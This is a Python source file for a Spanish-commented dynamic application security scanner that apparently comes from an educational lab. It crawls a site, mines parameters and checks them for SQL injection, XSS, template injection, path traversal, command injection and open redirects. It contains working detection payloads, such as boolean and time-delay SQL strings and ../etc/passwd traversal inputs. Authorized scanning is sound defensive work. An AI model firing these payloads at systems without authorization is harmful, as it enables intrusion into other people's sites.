"""Fuzzer DAST generico: ataca cualquier target, no solo el lab.

Flujo de un escaner dinamico real:
  1. SPIDER  - crawl ligero del sitio: links internos + formularios
  2. PARAM MINING - extrae parametros de query-strings y forms
  3. INYECCION - prueba cada parametro con payloads de deteccion y
     confirma con tecnicas robustas (sin falsos positivos):
       - SQLi error-based  (firma de error SQL en la respuesta)
       - SQLi boolean      (TRUE vs FALSE producen respuestas distintas)
       - SQLi time-based   (payload con delay -> latencia anomala)
       - XSS reflejado     (payload marcado se refleja sin escapar)
       - Command injection (token unico eco / time-based)
       - Path traversal    (contenido tipo /etc/passwd)
       - SSTI              ({{7*7}} -> 49)
       - Open redirect     (Location a dominio externo)

Pensado para auditar paginas propias con autorizacion. Respeta un
limite de paginas y timeouts; no realiza acciones destructivas.
"""
from __future__ import annotations

import re
import time
import uuid
from collections import deque
from dataclasses import dataclass, field
from datetime import datetime
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse
from urllib.robotparser import RobotFileParser

import requests

from attacks import exploitability, verify
from attacks._reflect import reflect_executable as _reflect_executable

# Los criterios de cmd y redirect ya se endurecieron una vez para
# cerrar falsos positivos reales (ver tests/test_fp_criteria.py). Se
# importan en lugar de reimplementarlos: duplicar la comprobacion es
# exactamente como el fuzzer se habia quedado con la version laxa.
from attacks.vectors.cmd import _echo_variants
from attacks.vectors.redirect import _escapes_origin
from lab import target_policy

try:
    from bs4 import BeautifulSoup
    _HAS_BS4 = True
except ImportError:
    _HAS_BS4 = False


_SQL_ERRORS = [
    "you have an error in your sql syntax", "warning: mysql",
    "unclosed quotation mark", "quoted string not properly terminated",
    "sqlite3.operationalerror", "sqlite3.", "near \"",
    "psycopg2.", "pg_query", "ora-0", "odbc", "sqlstate",
    "system.data.sqlclient", "microsoft odbc",
]
_MARK = "Fz9X7"   # marcador unico para XSS reflejado
_CMDTOK = "FUZZCMDTOK42"
# Senales de /etc/passwd o win.ini. Las "fuertes" son inequivocas y por
# si solas confirman; las "debiles" pueden aparecer en HTML normal y solo
# cuentan si hay 2+ Y no estaban ya en el baseline.
_PT_STRONG = ("root:x:0:0:", "daemon:x:1:1:", "nobody:x:")
_PT_WEAK = ("root:!", "[fonts]", "[extensions]", "[mci extensions]",
            "for 16-bit app support")
# SSTI canary: 8888*8888 = 78996544. 8 digitos, virtualmente nunca
# aparece por casualidad en HTML.
_SSTI_PROBE = "{{8888*8888}}"
_SSTI_EXPECT = "78996544"

# Retardo por CTE recursivo. Constante de modulo porque lo usan dos
# sitios: la deteccion y la verificacion posterior del hallazgo.
_DELAY_PAYLOAD = ("1' AND 1=(SELECT count(*) FROM (WITH RECURSIVE "
                  "r(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM r "
                  "WHERE i<9000000) SELECT i FROM r))-- -")

# Param mining: nombres de parametros comunes de alto valor. Un escaner
# real prueba estos en CADA endpoint aunque no esten enlazados en el
# HTML (params ocultos / no documentados).
_PARAM_WORDLIST = [
    "q", "search", "query", "s", "id", "page", "p", "url", "uri",
    "file", "filename", "path", "dir", "doc", "download", "template",
    "view", "name", "next", "redirect", "return", "returnurl", "dest",
    "continue", "host", "ip", "cmd", "exec", "ping", "domain", "lang",
    "ref", "callback", "data", "input", "msg", "content",
]

# Endpoints comunes donde suele haber params explotables (se combinan
# con la wordlist aunque el spider no los encuentre enlazados).
_ENDPOINT_HINTS = [
    "/", "/search", "/fetch", "/preview", "/redirect", "/download/",
    "/download", "/api/users", "/tools/ping", "/page", "/view",
    "/file", "/proxy", "/render", "/include",
]


@dataclass
class Finding:
    url: str
    param: str
    vuln: str
    severity: str
    payload: str
    evidence: str
    technique: str
    # Veredicto de corroboracion (attacks.verify). None = no se
    # verifico. Campo nuevo al final por compatibilidad.
    verdict: Optional[dict] = None
    # Demostracion de explotabilidad (attacks.exploitability).
    # None = no se intento. NOT_PROVEN no es lo mismo que refutado.
    exploit: Optional[dict] = None
    # El formulario por el que se encontro, si fue por POST. La
    # corroboracion tiene que repetir la prueba POR EL MISMO
    # TRANSPORTE: verificar por GET un hallazgo de POST no lo refuta,
    # lo deja INCONCLUSIVE -- y lo no corroborado no entra al
    # informe, asi que la deteccion se pierde en silencio.
    form: Optional[dict] = None

    def to_dict(self):
        from dataclasses import asdict
        return asdict(self)


@dataclass
class FuzzReport:
    target: str
    timestamp: str
    pages_crawled: int = 0
    params_tested: int = 0
    requests_sent: int = 0
    findings: List[Finding] = field(default_factory=list)
    crawled_urls: List[str] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)
    requests_skipped: int = 0   # omitidos por robots.txt
    # Conteo por estado tras corroborar (vacio si no se verifico).
    verdicts: Dict[str, int] = field(default_factory=dict)
    # Conteo por estado tras DEMOSTRAR explotabilidad. Campo nuevo
    # al final: `AttackResult` y compania son dataclasses con
    # defaults y los campos nuevos van detras.
    exploits: Dict[str, int] = field(default_factory=dict)

    def to_dict(self):
        d = {"target": self.target, "timestamp": self.timestamp,
             "pages_crawled": self.pages_crawled,
             "params_tested": self.params_tested,
             "requests_sent": self.requests_sent,
             "requests_skipped": self.requests_skipped,
             "crawled_urls": self.crawled_urls,
             "errors": self.errors,
             "verdicts": self.verdicts,
             "exploits": self.exploits,
             "findings": [f.to_dict() for f in self.findings]}
        return d

    @property
    def reportable(self) -> List[Finding]:
        """Hallazgos que deberian llegar al informe.

        Sin verificacion son todos (no hay motivo para descartar
        ninguno). Con verificacion, solo los que la superaron: un
        hallazgo refutado por el control negativo no es un hallazgo.
        """
        if not self.verdicts:
            return list(self.findings)
        return [f for f in self.findings
                if not f.verdict or f.verdict.get("reportable")]

    @property
    def demostrados(self) -> List[Finding]:
        """Solo los que RINDIERON algo, no solo los corroborados.

        Es la vista mas exigente del informe: cada uno devolvio del
        objetivo un dato que no viajaba en el payload, asi que no
        puede ser reflexion.

        NO sustituye a `reportable`. Un hallazgo corroborado y no
        demostrado sigue siendo un hallazgo: puede que sea explotable
        y que este modulo no sepa probarlo (no hay demostracion
        automatica para XSS ni para Open Redirect, por ejemplo).
        Tratar esta lista como "las unicas reales" convertiria un
        limite de la herramienta en una conclusion sobre el objetivo.
        """
        return [f for f in self.findings
                if (f.exploit or {}).get("status") == "EXPLOITABLE"]


class _Ctx:
    def __init__(self, sess, timeout, fast, delay=0.0, robots=None):
        self.sess = sess
        self.timeout = timeout
        self.fast = fast
        self.delay = max(0.0, delay)   # pausa cortes entre requests
        self.robots = robots           # RobotFileParser o None
        self.req = 0
        self.skipped = 0               # requests omitidos por robots.txt

    def _throttle(self):
        if self.delay:
            time.sleep(self.delay)

    def allowed(self, url) -> bool:
        if self.robots is None:
            return True
        try:
            return self.robots.can_fetch("*", url)
        except Exception:
            return True

    def get(self, url, **kw):
        if not self.allowed(url):
            self.skipped += 1
            return None
        kw.setdefault("timeout", self.timeout)
        kw.setdefault("allow_redirects", False)
        self.req += 1
        try:
            return self.sess.get(url, **kw)
        except requests.RequestException:
            return None
        finally:
            self._throttle()

    def post(self, url, **kw):
        if not self.allowed(url):
            self.skipped += 1
            return None
        kw.setdefault("timeout", self.timeout)
        kw.setdefault("allow_redirects", False)
        self.req += 1
        try:
            return self.sess.post(url, **kw)
        except requests.RequestException:
            return None
        finally:
            self._throttle()


# Campos que el formulario lleva por mecanica del framework, no por
# logica de la aplicacion. Inyectarlos hace que el servidor rechace
# la peticion entera y enmascare los campos que si importan.
_CAMPOS_TECNICOS = frozenset({
    "csrfmiddlewaretoken", "csrf_token", "_csrf", "__requestverificationtoken",
    "authenticity_token", "_token", "csrf",
})


def _load_robots(sess, base: str, timeout: float):
    """Descarga /robots.txt con la sesion del fuzzer y lo parsea.

    Se usa la sesion (no el fetch propio de RobotFileParser) para
    respetar timeout/User-Agent. Si falla, devuelve None (sin reglas).
    """
    pr = urlparse(base)
    robots_url = f"{pr.scheme}://{pr.netloc}/robots.txt"
    try:
        r = sess.get(robots_url, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r is None or r.status_code >= 400:
        return None
    rp = RobotFileParser()
    rp.set_url(robots_url)
    try:
        rp.parse(r.text.splitlines())
    except Exception:
        return None
    return rp


# ---------- SPIDER ----------
def _same_host(a: str, b: str) -> bool:
    return urlparse(a).netloc == urlparse(b).netloc


def _spider(ctx: _Ctx, base: str, max_pages: int,
            seeds: Optional[List[str]] = None) -> Tuple[
        List[str], List[dict]]:
    """Recorre el objetivo siguiendo enlaces, mas las semillas.

    **Seguir solo `<a href>` no alcanza la aplicacion entera.** Medido
    contra OWASP PyGoat: sus paginas indice (`/cmd`, `/sql`, `/xss`)
    NO enlazan a los laboratorios (`/cmd_lab`, `/sql_lab`, `/xssL`)
    con ancla -- la navegacion la hace JavaScript. El barrido visito
    51 paginas y encontro CERO formularios, no porque el objetivo no
    los tuviera, sino porque los que importan estaban a un salto que
    un spider de anclas no puede dar.

    `seeds` es la salida honesta: quien audita suele conocer rutas
    (de la documentacion, de un sitemap, del propio codigo) y puede
    darlas. Ejecutar el JavaScript del objetivo queda fuera de
    alcance, y fingir que se cubre seria peor que declararlo.
    """
    seen: Set[str] = set()
    q = deque([base])
    for sd in (seeds or []):
        nu = urljoin(base + "/", sd.lstrip("/"))
        if _same_host(base, nu):
            q.append(nu.split("#")[0])
    pages: List[str] = []
    forms: List[dict] = []
    while q and len(pages) < max_pages:
        url = q.popleft()
        if url in seen:
            continue
        seen.add(url)
        r = ctx.get(url)
        if r is None or r.status_code >= 400:
            continue
        ct = r.headers.get("Content-Type", "")
        if "html" not in ct.lower():
            continue
        pages.append(url)
        if not _HAS_BS4:
            # extraccion minima por regex
            for href in re.findall(r'href=["\']([^"\']+)', r.text):
                nu = urljoin(url, href)
                if _same_host(base, nu) and nu not in seen:
                    q.append(nu.split("#")[0])
            continue
        soup = BeautifulSoup(r.text, "html.parser")
        for a in soup.find_all("a", href=True):
            nu = urljoin(url, a["href"]).split("#")[0]
            if _same_host(base, nu) and nu not in seen:
                q.append(nu)
        for f in soup.find_all("form"):
            action = urljoin(url, f.get("action") or url)
            method = (f.get("method") or "get").lower()
            fields = []
            # Los valores que el formulario YA trae. Sin ellos, el
            # token anti-CSRF se sustituye por un valor inventado y el
            # servidor rechaza la peticion entera con 403: no se
            # prueba nada y el barrido parece limpio. Medido contra
            # OWASP PyGoat -- Django rechazaba cada POST y el informe
            # salia con cero hallazgos.
            values: Dict[str, str] = {}
            for inp in f.find_all(["input", "textarea", "select"]):
                nm = inp.get("name")
                if not nm:
                    continue
                fields.append(nm)
                v = inp.get("value")
                if v is not None:
                    values[nm] = v
            if fields:
                forms.append({"action": action, "method": method,
                              "fields": fields, "values": values})
    return pages, forms


# ---------- PARAM MINING ----------
def _params_from_url(url: str) -> List[str]:
    qs = parse_qs(urlparse(url).query)
    return list(qs.keys())


def _set_param(url: str, param: str, value: str) -> str:
    pr = urlparse(url)
    qs = parse_qs(pr.query)
    qs[param] = [value]
    new_q = urlencode({k: v[0] for k, v in qs.items()})
    return urlunparse((pr.scheme, pr.netloc, pr.path, pr.params,
                       new_q, ""))


# ---------- INYECCIONES ----------
def _baseline(ctx, url):
    r = ctx.get(url)
    return (r.text if r is not None else ""), (
        r.status_code if r is not None else 0)


def _median(xs):
    s = sorted(xs)
    n = len(s)
    if n == 0:
        return 0.0
    mid = n // 2
    return s[mid] if n % 2 else (s[mid - 1] + s[mid]) / 2.0


# ---------------------------------------------------------------
# Criterios de confirmacion (puros)
# ---------------------------------------------------------------
# Aislados para poder fijarlos en tests/test_fuzzer_fp.py. El fuzzer
# corre contra objetivos arbitrarios, asi que un criterio laxo no solo
# ensucia el reporte: acusa de vulnerable a un sitio ajeno.


def _parsed_as_html(resp) -> bool:
    """True si el navegador parsearia la respuesta como HTML.

    Un marcador con markup dentro de application/json no ejecuta nada:
    el navegador no abre etiquetas dentro de un string JSON. Reclamar
    XSS ahi es un falso positivo aunque el marcador vuelva intacto.

    Sin Content-Type se asume HTML: es lo conservador — preferimos
    revisar un hallazgo de mas que perder uno real.
    """
    ctype = ""
    try:
        ctype = (resp.headers.get("Content-Type") or "").lower()
    except Exception:
        return True
    if not ctype:
        return True
    if "html" in ctype or "xml" in ctype:
        return True
    # json, javascript, plain, csv, imagenes, binarios...
    return False


def _is_redirect(status: int) -> bool:
    """3xx: el cuerpo lo escribe el framework, no la aplicacion."""
    return 300 <= int(status or 0) < 400


def _cmd_token_executed(text: str, payload: str,
                        token: str = "") -> bool:
    """True solo si el token aparece FUERA del eco del payload.

    El formulario re-pinta lo enviado y lo hace escapado (`&` vuelve
    como `&amp;`), asi que borrar unicamente la forma cruda dejaba el
    token del propio payload en la pagina y lo contabamos como
    ejecucion. Se borran todas las variantes del eco antes de buscar.

    `token` permite usar un marcador distinto al del barrido: la
    verificacion usa uno nuevo para que el estado previo del objetivo
    no pueda darla por buena.
    """
    cleaned = text or ""
    for variant in _echo_variants(payload):
        cleaned = cleaned.replace(variant, "")
    return (token or _CMDTOK) in cleaned


def _boolean_divergence(len_true: int, len_false: int, len_base: int,
                        natural: int) -> bool:
    """SQLi booleana: TRUE y FALSE divergen mas que el ruido de la pagina.

    Muchas paginas cambian de tamano entre peticiones (tokens CSRF,
    timestamps, anuncios). `natural` es esa varianza medida en vivo; el
    margen se calcula sobre ella para no confundir ruido con senal.
    """
    margin = max(120, natural * 4)
    true_like_base = abs(len_true - len_base) <= margin // 2
    false_diverges = abs(len_false - len_base) > margin
    return (abs(len_true - len_false) > margin
            and (true_like_base or false_diverges))


def _time_based_confirms(base_median: float, injected_min: float) -> bool:
    """SQLi temporal: el PEOR caso inyectado sigue muy sobre el baseline.

    Se usa el minimo de las muestras inyectadas (el caso mas
    conservador) contra la mediana del baseline, y se exigen las dos
    condiciones -diferencia absoluta y factor- para que un pico de red
    aislado no alcance por si solo.
    """
    return (injected_min - base_median > 2.0
            and injected_min > base_median * 2.5 + 1.0)


def _test_param(ctx: _Ctx, url: str, param: str,
                base_text: str,
                form: Optional[dict] = None) -> Optional[Finding]:
    """Bateria de inyeccion sobre UN parametro.

    `form` decide el TRANSPORTE, no el criterio. Sin el, el valor viaja
    en la query (GET); con el, en el cuerpo de ese formulario (POST).
    Los criterios de exito son exactamente los mismos, y eso importa:
    duplicarlos para POST es como el fuzzer se quedo una vez con la
    version vieja del criterio de `cmd`.

    Medido contra OWASP PyGoat, que es de autoria ajena: **43 de sus
    46 entradas de usuario son `request.POST`**. Con solo GET el
    barrido daba 0 hallazgos sobre 12.560 peticiones -- no porque el
    objetivo estuviera sano, sino porque no se le estaba preguntando
    por donde recibe.
    """
    if form is None:
        def _enviar(valor):
            return ctx.get(_set_param(url, param, valor))
    else:
        _campos = list(form.get("fields") or [])
        _valores = dict(form.get("values") or {})
        _accion = form.get("action") or url

        def _enviar(valor):
            # Los demas campos van con un valor inocuo: se prueba UN
            # parametro por vez, como en GET, para que el hallazgo
            # senale al campo correcto.
            data = {x: _valores.get(x, "1") for x in _campos}
            data[param] = valor
            return ctx.post(_accion, data=data)

    # ---- XSS reflejado ----
    # El tag <x{MARK}> solo sobrevive literal si el server NO escapo '<'.
    # Ademas exigimos que no este dentro de <textarea>/<script> (donde no
    # ejecuta) para no inflar el hallazgo.
    xss = f"<x{_MARK}>'\"`"
    r = _enviar(xss)
    if (r is not None and not _is_redirect(r.status_code)
            and _parsed_as_html(r) and f"<x{_MARK}>" in r.text
            and _reflect_executable(r.text, f"<x{_MARK}>")):
        return Finding(url, param, "XSS Reflejado", "MEDIUM", xss,
                       f"payload reflejado sin escapar (<x{_MARK}>)",
                       "reflected-marker")

    base_low = (base_text or "").lower()

    # ---- SSTI ----
    # Probe de 8 digitos: solo dispara si el resultado aritmetico aparece
    # y NO estaba ya en el baseline (descarta numeros que la pagina pinta
    # de por si) y el template no se devolvio literal.
    r = _enviar(_SSTI_PROBE)
    if (r is not None and _SSTI_EXPECT in r.text
            and _SSTI_EXPECT not in base_text
            and _SSTI_PROBE not in r.text):
        return Finding(url, param, "SSTI", "CRITICAL", _SSTI_PROBE,
                       f"expresion evaluada a {_SSTI_EXPECT}",
                       "template-eval")

    # ---- SQLi error-based ----
    # Solo cuenta una firma de error que NO estuviera ya en el baseline:
    # asi una pagina de docs que muestra "SQL syntax" como ejemplo no es
    # un falso positivo.
    r = _enviar("'\"`)")
    if r is not None:
        low = r.text.lower()
        for sig in _SQL_ERRORS:
            if sig in low and sig not in base_low:
                return Finding(url, param, "SQL Injection", "CRITICAL",
                               "'\"`)", f"error SQL: {sig}",
                               "error-based")

    # ---- SQLi boolean-based ----
    # Medimos la varianza natural de la pagina (dos baselines): muchas
    # paginas cambian de tamano entre requests (CSRF tokens, timestamps,
    # anuncios). Solo es senal si TRUE y FALSE divergen MUCHO mas que esa
    # varianza, y ademas una de las dos se parece al baseline.
    b2 = _enviar("1")
    natural = abs(len(b2.text) - len(base_text)) if b2 is not None else 0
    rt = _enviar("1' OR '1'='1")
    rf = _enviar("1' AND '1'='2")
    if rt is not None and rf is not None and rt.status_code == 200:
        lt, lf, lb = len(rt.text), len(rf.text), len(base_text)
        margin = max(120, natural * 4)
        if _boolean_divergence(lt, lf, lb, natural):
            return Finding(url, param, "SQL Injection", "CRITICAL",
                           "OR '1'='1  vs  AND '1'='2",
                           f"TRUE({lt}B)/FALSE({lf}B) divergen "
                           f">{margin}B (ruido base ~{natural}B)",
                           "boolean-blind")

    # ---- Path traversal ----
    # Una firma fuerte (root:x:0:0:) confirma sola. Las debiles solo
    # cuentan si hay 2+ y no estaban ya en el baseline.
    for pl in ("../../../../etc/passwd",
               "..%2f..%2f..%2f..%2fetc%2fpasswd",
               "../../../../windows/win.ini",
               "../lab_etc/passwd"):
        r = _enviar(pl)
        if r is None:
            continue
        txt = r.text
        if any(s in txt for s in _PT_STRONG):
            return Finding(url, param, "Path Traversal", "HIGH", pl,
                           "contenido tipo /etc/passwd o win.ini",
                           "file-read")
        weak = [s for s in _PT_WEAK
                if s in txt and s not in base_text]
        if len(weak) >= 2:
            return Finding(url, param, "Path Traversal", "HIGH", pl,
                           f"multiples firmas de archivo de sistema: "
                           f"{weak}", "file-read")

    # ---- Open redirect ----
    r = _enviar("https://evil.example.com")
    if r is not None and r.status_code in (301, 302, 303, 307, 308):
        loc = r.headers.get("Location", "")
        # `"evil.example.com" in loc` matchea aunque el host vaya
        # dentro del path propio (/%5C/evil...). Hay que resolver el
        # Location como lo haria el navegador y comparar el host.
        host = _escapes_origin(url, loc)
        if host:
            return Finding(url, param, "Open Redirect", "MEDIUM",
                           "https://evil.example.com",
                           f"Location: {loc} -> host {host}", "redirect")

    # ---- Command injection (eco token) ----
    for sep in (";", "|", "&&", "`"):
        pl = f"127.0.0.1 {sep} echo {_CMDTOK}"
        r = _enviar(pl)
        # El cuerpo de un 3xx lo genera el framework (incluye la URL
        # pedida, con el payload dentro) y no la aplicacion: no puede
        # ser evidencia de que se ejecuto nada.
        if (r is not None and not _is_redirect(r.status_code)
                and _cmd_token_executed(r.text, pl)):
            return Finding(url, param, "Command Injection", "CRITICAL",
                           pl, f"token {_CMDTOK} ejecutado",
                           "echo-token")

    # ---- SQLi time-based (solo si no fast) ----
    # Varias muestras + mediana para no confundir un pico de red con una
    # inyeccion: exigimos que el PEOR caso inyectado siga muy por encima
    # del baseline mediano.
    if not ctx.fast:
        try:
            base_samples = []
            for _ in range(3):
                t0 = time.time()
                _enviar("1")
                base_samples.append(time.time() - t0)
            tb = _median(base_samples)
            delay = _DELAY_PAYLOAD
            inj_samples = []
            for _ in range(2):
                t0 = time.time()
                _enviar(delay)
                inj_samples.append(time.time() - t0)
            ti = min(inj_samples)   # el caso mas conservador
            if _time_based_confirms(tb, ti):
                return Finding(url, param, "SQL Injection", "CRITICAL",
                               "WITH RECURSIVE (delay)",
                               f"latencia base~{tb:.2f}s "
                               f"inyeccion(min)~{ti:.2f}s", "time-based")
        except Exception:
            pass
    return None


# ---------------------------------------------------------------
# Verificacion de hallazgos (corroboracion)
# ---------------------------------------------------------------
# Contra los targets del lab el ground-truth se conoce, asi que un falso
# positivo se ve en la matriz de confusion. Contra un host desplegado no
# hay con que contrastar: un hallazgo es una AFIRMACION. Antes de
# reportarlo se re-prueba N veces con el payload y N veces con un valor
# benigno de la misma forma (ver attacks/verify.py). Si el control
# tambien dispara, el criterio media algo propio de la pagina.
#
# Coste: 2 * reps peticiones POR HALLAZGO, y solo sobre hallazgos ya
# detectados. Nunca durante el barrido.

# Para estas dos tecnicas el `payload` del Finding es una etiqueta
# legible, no un valor enviable: hay que traducirlo.
_VERIFY_VALUE = {
    "boolean-blind": "1' AND '1'='2",
    "time-based": _DELAY_PAYLOAD,
}


def _nonce() -> str:
    """Marcador irrepetible para una verificacion."""
    return uuid.uuid4().hex[:8]


def _verify_value_for(f: "Finding", nonce: str = "") -> str:
    """Valor realmente enviable que reproduce ese hallazgo.

    Para las tecnicas basadas en marcador se usa uno NUEVO en cada
    verificacion. Reutilizar el marcador fijo del barrido hacia que el
    estado previo del objetivo contaminara la prueba: si una peticion
    anterior dejo el marcador almacenado (el CMS tiene XSS persistente),
    la pagina lo devuelve aunque el parametro no lo refleje, y entonces
    el control benigno tambien dispara. Medido contra el CMS del lab:
    37 de 81 hallazgos refutados por esa contaminacion.
    """
    tech = f.technique
    if nonce:
        if tech == "reflected-marker":
            return f"<x{nonce}>"
        if tech == "echo-token":
            return f"127.0.0.1 ; echo {nonce}"
        if tech == "template-eval":
            a, b = _ssti_operands(nonce)
            return "{{" + f"{a}*{b}" + "}}"
    return _VERIFY_VALUE.get(tech, f.payload)


def _ssti_operands(nonce: str):
    """Par de operandos derivado del nonce, estable para ese nonce.

    El resultado aritmetico hace de marcador, asi que tiene que cambiar
    entre verificaciones por la misma razon que el resto.
    """
    h = int(nonce[:6], 16)
    a = 1000 + (h % 8000)
    b = 1000 + ((h // 8000) % 8000)
    return a, b


def _probe_for(ctx, f: "Finding", base_text: str, natural: int,
               nonce: str = ""):
    """Devuelve `probe(valor) -> Optional[bool]` para ese hallazgo.

    Re-aplica EXACTAMENTE el mismo criterio que lo detecto. Si se usara
    uno mas laxo, la verificacion confirmaria cosas que la deteccion no
    habria encontrado; si se usara uno mas estricto, refutaria hallazgos
    validos.
    """
    # El prefijo `post/` es para el informe -- dice por donde se
    # encontro-- pero el despacho es por la TECNICA. Compararlo entero
    # no casaba con ninguna rama y el sondeo devolvia None: el hallazgo
    # quedaba INCONCLUSIVE y, como lo no corroborado no entra al
    # informe, la deteccion se perdia sin dejar rastro. El transporte
    # ya lo decide `f.form`, no el nombre.
    tech = f.technique.split("/")[-1]
    marker = f"<x{nonce}>" if nonce else f"<x{_MARK}>"
    cmd_token = nonce or _CMDTOK
    ssti_expect = _SSTI_EXPECT
    if nonce and tech == "template-eval":
        a, b = _ssti_operands(nonce)
        ssti_expect = str(a * b)
    margin = max(120, natural * 4)

    # Mismo transporte que la deteccion. `_set_param` mete el valor en
    # la query; si el hallazgo salio de un formulario POST hay que
    # mandarlo en el cuerpo, con los valores que el formulario traia.
    if f.form:
        _campos = list(f.form.get("fields") or [])
        _valores = dict(f.form.get("values") or {})
        _accion = f.form.get("action") or f.url

        def _lanzar(value):
            data = {x: _valores.get(x, "1") for x in _campos}
            data[f.param] = value
            return ctx.post(_accion, data=data)
    else:
        def _lanzar(value):
            return ctx.get(_set_param(f.url, f.param, value))

    def probe(value):
        if tech == "time-based":
            t0 = time.time()
            r = _lanzar(value)
            elapsed = time.time() - t0
            if r is None:
                return None
            return elapsed > 2.0

        r = _lanzar(value)
        if r is None:
            return None
        txt = r.text or ""

        if tech == "reflected-marker":
            if _is_redirect(r.status_code) or not _parsed_as_html(r):
                return False
            return marker in txt and _reflect_executable(txt, marker)
        if tech == "template-eval":
            return ssti_expect in txt and ssti_expect not in base_text
        if tech == "error-based":
            low, base_low = txt.lower(), (base_text or "").lower()
            return any(sig in low and sig not in base_low
                       for sig in _SQL_ERRORS)
        if tech == "file-read":
            if any(sig in txt for sig in _PT_STRONG):
                return True
            weak = [sig for sig in _PT_WEAK
                    if sig in txt and sig not in base_text]
            return len(weak) >= 2
        if tech == "redirect":
            if r.status_code not in (301, 302, 303, 307, 308):
                return False
            return bool(_escapes_origin(f.url, r.headers.get("Location", "")))
        if tech == "echo-token":
            if _is_redirect(r.status_code):
                return False
            return _cmd_token_executed(txt, value, token=cmd_token)
        if tech == "boolean-blind":
            return abs(len(txt) - len(base_text)) > margin
        return None

    return probe


def verify_finding(ctx, f: "Finding", base_text: str = "",
                   natural: int = 0, reps: int = 3):
    """Corrobora un hallazgo y le adjunta el veredicto. Lo devuelve."""
    nonce = _nonce()
    probe = _probe_for(ctx, f, base_text, natural, nonce)
    v = verify.corroborate(probe, _verify_value_for(f, nonce),
                           technique=f.technique, reps=reps)
    f.verdict = v.to_dict()
    return v


def run_fuzzer(base_url: str, timeout: float = 5.0,
               max_pages: int = 25, fast: bool = False,
               delay: float = 0.0, respect_robots: bool = False,
               progress_cb=None,
               authorized: bool = False,
               verify_findings: bool = False,
               verify_reps: int = 3,
               exploit_check: bool = True,
               cookies: Optional[Dict[str, str]] = None,
               seeds: Optional[List[str]] = None) -> FuzzReport:
    base = target_policy.normalize(base_url).rstrip("/")
    # RNF-02: hosts externos solo con autorizacion explicita.
    target_policy.check(base, authorized=authorized, what="el fuzzer")
    rep = FuzzReport(target=base, timestamp=datetime.now().isoformat())
    sess = requests.Session()
    sess.headers["User-Agent"] = "CyberSec-CMS-Lab Fuzzer (Educational)"
    sess.max_redirects = 3
    # Sesion ya autenticada, si quien llama la tiene. Sin esto, un
    # objetivo que exige login se audita entero desde su pagina de
    # acceso: medido contra OWASP PyGoat, 11.001 peticiones para
    # recorrer UNA pagina, porque todo redirige a /login/. La
    # superficie real de una aplicacion casi siempre esta detras del
    # login, asi que sin esto no se esta auditando la aplicacion,
    # se esta auditando su puerta.
    # El fuzzer NO inicia sesion por su cuenta: cada aplicacion tiene
    # su formulario y adivinarlo seria otra fuente de falsos. Quien
    # llama se autentica y pasa las cookies.
    if cookies:
        sess.cookies.update(cookies)

    def _say(m):
        if progress_cb:
            try:
                progress_cb(m)
            except Exception:
                pass

    robots = None
    if respect_robots:
        robots = _load_robots(sess, base, timeout)
        _say("robots.txt: reglas cargadas" if robots is not None
             else "robots.txt: sin reglas (no encontrado)")
    ctx = _Ctx(sess, timeout, fast, delay=delay, robots=robots)

    _say("spider: crawleando el sitio...")
    pages, forms = _spider(ctx, base, max_pages, seeds)
    rep.pages_crawled = len(pages)
    rep.crawled_urls = pages[:50]
    _say(f"spider: {len(pages)} paginas, {len(forms)} formularios")

    # endpoints con parametros GET ya presentes en la URL
    targets: List[Tuple[str, str]] = []  # (url, param)
    for u in pages:
        for pn in _params_from_url(u):
            targets.append((u, pn))
    # forms GET -> sinteticos
    for fm in forms:
        if fm["method"] == "get":
            for fld in fm["fields"]:
                targets.append((_set_param(fm["action"], fld, "1"), fld))

    # ---- PARAM MINING: probar params ocultos en cada endpoint ----
    # base de endpoints = paths crawleados (sin query) + hints comunes
    endpoints: Set[str] = set()
    for u in pages:
        pr = urlparse(u)
        endpoints.add(f"{pr.scheme}://{pr.netloc}{pr.path}")
    for hint in _ENDPOINT_HINTS:
        endpoints.add(base + hint)
    # filtrar a endpoints vivos (status < 400) para no fuzzear 404s
    live_eps = []
    for ep in sorted(endpoints):
        r = ctx.get(ep)
        if r is not None and r.status_code < 500:
            live_eps.append(ep)
    _say(f"param mining: {len(live_eps)} endpoints vivos x "
         f"{len(_PARAM_WORDLIST)} params")
    for ep in live_eps:
        for pn in _PARAM_WORDLIST:
            targets.append((_set_param(ep, pn, "1"), pn))

    # dedup
    uniq = list({(u, p) for u, p in targets})
    _say(f"param mining: {len(uniq)} (endpoint,param) a fuzzear")

    # Canario multi-detector: si la respuesta NO cambia vs baseline ni
    # refleja el marcador, el param es ignorado -> se descarta sin
    # gastar la bateria completa (de ~12 a ~1-2 requests por combo).
    _CANARY = f"{_MARK}'\"{_SSTI_PROBE}"

    def _interesting(u, pn, base_text, natural):
        r = ctx.get(_set_param(u, pn, _CANARY))
        if r is None:
            return False
        t = r.text or ""
        base_low = (base_text or "").lower()
        # marcador reflejado -> el param entra al output
        if _MARK in t:
            return True
        # SSTI evaluado y no presente en baseline
        if _SSTI_EXPECT in t and _SSTI_EXPECT not in base_text:
            return True
        low = t.lower()
        # error SQL NUEVO (no estaba en baseline) -> el param toca la query
        if any(s in low and s not in base_low for s in _SQL_ERRORS):
            return True
        # cambio de tamano que supere el ruido natural de la pagina
        margin = max(80, natural * 4)
        return abs(len(t) - len(base_text)) > margin

    seen_vuln = set()
    deep = 0
    # cache de baseline+ruido por endpoint (evita re-pedir por cada param)
    _ep_base: Dict[str, Tuple[str, int]] = {}
    for i, (u, pn) in enumerate(uniq):
        ep_key = u.split("?")[0]
        if ep_key not in _ep_base:
            b1, _ = _baseline(ctx, u)
            b2, _ = _baseline(ctx, u)
            _ep_base[ep_key] = (b1, abs(len(b1) - len(b2)))
        base_text, natural = _ep_base[ep_key]
        rep.params_tested += 1
        if not _interesting(u, pn, base_text, natural):
            continue
        deep += 1
        _say(f"deep-fuzz [{deep}] {urlparse(u).path}?{pn}=")
        try:
            f = _test_param(ctx, u, pn, base_text)
        except Exception as e:
            rep.errors.append(f"{u} {pn}: {e}")
            f = None
        if f:
            key = (urlparse(f.url).path, f.param, f.vuln)
            if key not in seen_vuln:
                seen_vuln.add(key)
                rep.findings.append(f)
                _say(f"  >> {f.vuln} en '{f.param}' ({f.technique})")

    # ---- VERIFICACION: corroborar cada hallazgo antes de reportarlo ----
    # Se hace al final, sobre hallazgos ya detectados, para no encarecer
    # el barrido. Los refutados NO se borran: quedan con su veredicto
